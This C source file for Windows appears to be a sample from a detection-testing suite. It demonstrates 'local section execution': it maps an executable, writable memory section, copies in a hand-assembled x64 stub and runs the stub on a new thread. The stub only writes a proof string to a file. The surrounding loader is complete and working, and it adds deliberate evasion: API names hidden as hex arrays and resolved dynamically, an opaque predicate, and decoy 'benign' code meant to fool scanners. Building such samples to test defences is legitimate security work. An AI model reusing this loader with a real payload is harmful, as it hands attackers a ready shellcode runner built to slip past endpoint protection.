
#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

#define SAMPLE_ID      "g1_06_local_section"
#define TECHNIQUE_NAME "LocalSectionExecution"

#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300

typedef struct _THREAD_PARAMS {
    UINT_PTR pfnCreateFileA;      // offset 0x00
    UINT_PTR pfnWriteFile;        // offset 0x08
    UINT_PTR pfnCloseHandle;      // offset 0x10
    UINT_PTR pProofFilePath;      // offset 0x18
    UINT_PTR pProofString;        // offset 0x20
    DWORD    dwProofStringLen;    // offset 0x28
    DWORD    dwBytesWritten;      // offset 0x2C
    DWORD    dwStatus;            // offset 0x30
} THREAD_PARAMS;


static const unsigned char g_StubX64[] = {
    0x53,                                            // push rbx
    0x56,                                            // push rsi
    0x48, 0x83, 0xEC, 0x48,                         // sub rsp, 0x48
    0x48, 0x89, 0xCB,                               // mov rbx, rcx
    0x48, 0x8B, 0x4B, 0x18,                         // mov rcx, [rbx + 0x18] (filePath)
    0xBA, 0x00, 0x00, 0x00, 0x40,                   // mov edx, 0x40000000 (GENERIC_WRITE)
    0x45, 0x31, 0xC0,                               // xor r8d, r8d (share = 0)
    0x45, 0x31, 0xC9,                               // xor r9d, r9d (sec = NULL)
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x20], 2 (CREATE_ALWAYS)
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x28], 0x80 (NORMAL)
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x30], 0
    0xFF, 0x13,                                     // call [rbx] (pfnCreateFileA)
    0x48, 0x83, 0xF8, 0xFF,                         // cmp rax, -1
    0x74, 0x2D,                                     // je exit_fail (+0x2D bytes)
    0x48, 0x89, 0xC6,                               // mov rsi, rax (hFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0x48, 0x8B, 0x53, 0x20,                         // mov rdx, [rbx + 0x20] (proofStr)
    0x44, 0x8B, 0x43, 0x28,                         // mov r8d, [rbx + 0x28] (strLen)
    0x4C, 0x8D, 0x4B, 0x2C,                         // lea r9, [rbx + 0x2C] (&bytesWritten)
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x20], 0
    0xFF, 0x53, 0x08,                               // call [rbx + 0x08] (pfnWriteFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0xFF, 0x53, 0x10,                               // call [rbx + 0x10] (pfnCloseHandle)
    0xC7, 0x43, 0x30, 0x00, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x30], 0 (dwStatus = 0)
    0xEB, 0x07,                                     // jmp exit_clean (+7 bytes)
    0xC7, 0x43, 0x30, 0x01, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x30], 1 (dwStatus = 1)
    0x48, 0x83, 0xC4, 0x48,                         // add rsp, 0x48
    0x5E,                                           // pop rsi
    0x5B,                                           // pop rbx
    0x31, 0xC0,                                     // xor eax, eax
    0xC3                                            // ret
};

static int format_c1_proof_string(const char *sample_id, const char *technique, char *out_buf, size_t buf_size)
{
    SYSTEMTIME st;
    FILETIME ft;
    GetSystemTime(&st);
    SystemTimeToFileTime(&st, &ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", sample_id, (unsigned long long)unix_ts);
    uint32_t checksum = c1_crc32(chk_input, strlen(chk_input));

    return snprintf(out_buf, buf_size, "%s|%s|%llu|%08x\n",
                    sample_id, technique, (unsigned long long)unix_ts, checksum);
}

typedef HANDLE (WINAPI *pfn_CreateThread_t)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
typedef DWORD (WINAPI *pfn_WaitForSingleObject_t)(HANDLE, DWORD);
typedef BOOL (WINAPI *pfn_CloseHandle_t)(HANDLE);
typedef HANDLE (WINAPI *pfn_CreateFileMappingA_t)(HANDLE, LPSECURITY_ATTRIBUTES, DWORD, DWORD, DWORD, LPCSTR);
typedef LPVOID (WINAPI *pfn_MapViewOfFile_t)(HANDLE, DWORD, DWORD, DWORD, SIZE_T);
typedef BOOL (WINAPI *pfn_UnmapViewOfFile_t)(LPCVOID);

static void _native_workload_102(void) {
    /* NATIVE_BENIGN_WORKLOAD */
    volatile unsigned int buf[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    volatile unsigned int sum = 0;
    for (int i = 0; i < 8; i++) {
        sum = (sum << 3) ^ (buf[i] + (i * 17));
    }
}

int main(void)
{
    /* NATIVE_OPAQUE_PREDICATE */
    volatile int _native_cond = (sizeof(void*) >= 4);
    if (!_native_cond) return 0;

    /* NATIVE_BENIGN_IAT */
    SYSTEM_INFO _native_si;
    GetSystemInfo(&_native_si);
    volatile DWORD _native_page_size = _native_si.dwPageSize;
    (void)_native_page_size;

    _native_workload_102();

    /* NATIVE_DYNAMIC_API_RESOLVED */
    char s_k32[] = {0x6b, 0x65, 0x72, 0x6e, 0x65, 0x6c, 0x33, 0x32, 0x2e, 0x64, 0x6c, 0x6c, 0x00};
    HMODULE h_k32 = LoadLibraryA(s_k32);
    if (!h_k32) return 1;
    char s_CreateThread[] = {0x43, 0x72, 0x65, 0x61, 0x74, 0x65, 0x54, 0x68, 0x72, 0x65, 0x61, 0x64, 0x00};
    pfn_CreateThread_t pfn_CreateThread = (pfn_CreateThread_t)GetProcAddress(h_k32, s_CreateThread);
    if (!pfn_CreateThread) return 1;
    char s_WaitForSingleObject[] = {0x57, 0x61, 0x69, 0x74, 0x46, 0x6f, 0x72, 0x53, 0x69, 0x6e, 0x67, 0x6c, 0x65, 0x4f, 0x62, 0x6a, 0x65, 0x63, 0x74, 0x00};
    pfn_WaitForSingleObject_t pfn_WaitForSingleObject = (pfn_WaitForSingleObject_t)GetProcAddress(h_k32, s_WaitForSingleObject);
    if (!pfn_WaitForSingleObject) return 1;
    char s_CloseHandle[] = {0x43, 0x6c, 0x6f, 0x73, 0x65, 0x48, 0x61, 0x6e, 0x64, 0x6c, 0x65, 0x00};
    pfn_CloseHandle_t pfn_CloseHandle = (pfn_CloseHandle_t)GetProcAddress(h_k32, s_CloseHandle);
    if (!pfn_CloseHandle) return 1;
    char s_CreateFileMappingA[] = {0x43, 0x72, 0x65, 0x61, 0x74, 0x65, 0x46, 0x69, 0x6c, 0x65, 0x4d, 0x61, 0x70, 0x70, 0x69, 0x6e, 0x67, 0x41, 0x00};
    pfn_CreateFileMappingA_t pfn_CreateFileMappingA = (pfn_CreateFileMappingA_t)GetProcAddress(h_k32, s_CreateFileMappingA);
    if (!pfn_CreateFileMappingA) return 1;
    char s_MapViewOfFile[] = {0x4d, 0x61, 0x70, 0x56, 0x69, 0x65, 0x77, 0x4f, 0x66, 0x46, 0x69, 0x6c, 0x65, 0x00};
    pfn_MapViewOfFile_t pfn_MapViewOfFile = (pfn_MapViewOfFile_t)GetProcAddress(h_k32, s_MapViewOfFile);
    if (!pfn_MapViewOfFile) return 1;
    char s_UnmapViewOfFile[] = {0x55, 0x6e, 0x6d, 0x61, 0x70, 0x56, 0x69, 0x65, 0x77, 0x4f, 0x66, 0x46, 0x69, 0x6c, 0x65, 0x00};
    pfn_UnmapViewOfFile_t pfn_UnmapViewOfFile = (pfn_UnmapViewOfFile_t)GetProcAddress(h_k32, s_UnmapViewOfFile);
    if (!pfn_UnmapViewOfFile) return 1;

    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        fprintf(stderr, "[-] GetModuleHandleA(kernel32) failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    THREAD_PARAMS params;
    memset(&params, 0, sizeof(params));
    params.pfnCreateFileA = (UINT_PTR)GetProcAddress(hKernel32, "CreateFileA");
    params.pfnWriteFile   = (UINT_PTR)GetProcAddress(hKernel32, "WriteFile");
    params.pfnCloseHandle = (UINT_PTR)GetProcAddress(hKernel32, "CloseHandle");

    if (!params.pfnCreateFileA || !params.pfnWriteFile || !params.pfnCloseHandle) {
        fprintf(stderr, "[-] Failed to resolve required Win32 APIs\n");
        return EXIT_FAILURE;
    }

    char proofString[512];
    int proofLen = format_c1_proof_string(SAMPLE_ID, TECHNIQUE_NAME, proofString, sizeof(proofString));
    if (proofLen <= 0) {
        fprintf(stderr, "[-] Failed to format C1 proof string\n");
        return EXIT_FAILURE;
    }

    const char *proofPath = C1_PROOF_PATH;

    const SIZE_T sectionSize = 4096;
    HANDLE hMap = pfn_CreateFileMappingA(
        INVALID_HANDLE_VALUE,
        NULL,
        PAGE_EXECUTE_READWRITE,
        0,
        (DWORD)sectionSize,
        NULL
    );
    if (!hMap) {
        fprintf(stderr, "[-] CreateFileMappingA failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Created file mapping section handle: %p\n", hMap);

    LPVOID pView = pfn_MapViewOfFile(
        hMap,
        FILE_MAP_ALL_ACCESS | FILE_MAP_EXECUTE,
        0,
        0,
        sectionSize
    );
    if (!pView) {
        fprintf(stderr, "[-] MapViewOfFile failed: %lu\n", GetLastError());
        pfn_CloseHandle(hMap);
        return EXIT_FAILURE;
    }
    printf("[+] Mapped section view at: 0x%p\n", pView);

    params.pProofFilePath   = (UINT_PTR)((BYTE *)pView + OFFSET_FILEPATH);
    params.pProofString     = (UINT_PTR)((BYTE *)pView + OFFSET_PROOFSTR);
    params.dwProofStringLen = (DWORD)proofLen;
    params.dwBytesWritten   = 0;
    params.dwStatus         = (DWORD)-1;

    memcpy((BYTE *)pView + OFFSET_STUB, g_StubX64, sizeof(g_StubX64));
    memcpy((BYTE *)pView + OFFSET_PARAMS, &params, sizeof(params));
    memcpy((BYTE *)pView + OFFSET_FILEPATH, proofPath, strlen(proofPath) + 1);
    memcpy((BYTE *)pView + OFFSET_PROOFSTR, proofString, proofLen + 1);

    FlushInstructionCache(GetCurrentProcess(), pView, sectionSize);

    DWORD threadId = 0;
    HANDLE hThread = pfn_CreateThread(
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)((BYTE *)pView + OFFSET_STUB),
        (LPVOID)((BYTE *)pView + OFFSET_PARAMS),
        0,
        &threadId
    );
    if (!hThread) {
        fprintf(stderr, "[-] CreateThread failed: %lu\n", GetLastError());
        pfn_UnmapViewOfFile(pView);
        pfn_CloseHandle(hMap);
        return EXIT_FAILURE;
    }
    printf("[+] Thread %lu running inside section view at 0x%p\n", threadId, (BYTE *)pView + OFFSET_STUB);

    DWORD waitResult = pfn_WaitForSingleObject(hThread, 5000);
    pfn_CloseHandle(hThread);

    if (waitResult != WAIT_OBJECT_0) {
        fprintf(stderr, "[-] Section thread timed out.\n");
        pfn_UnmapViewOfFile(pView);
        pfn_CloseHandle(hMap);
        return EXIT_FAILURE;
    }

    THREAD_PARAMS *pResult = (THREAD_PARAMS *)((BYTE *)pView + OFFSET_PARAMS);
    if (pResult->dwStatus != 0) {
        fprintf(stderr, "[-] Injected section payload reported failure: status = %lu (bytes written: %lu)\n",
                pResult->dwStatus, pResult->dwBytesWritten);
        pfn_UnmapViewOfFile(pView);
        pfn_CloseHandle(hMap);
        return EXIT_FAILURE;
    }

    pfn_UnmapViewOfFile(pView);
    pfn_CloseHandle(hMap);

    printf("[+] Local section injection executed successfully. Proof written entirely by injected payload.\n");
    return EXIT_SUCCESS;
}
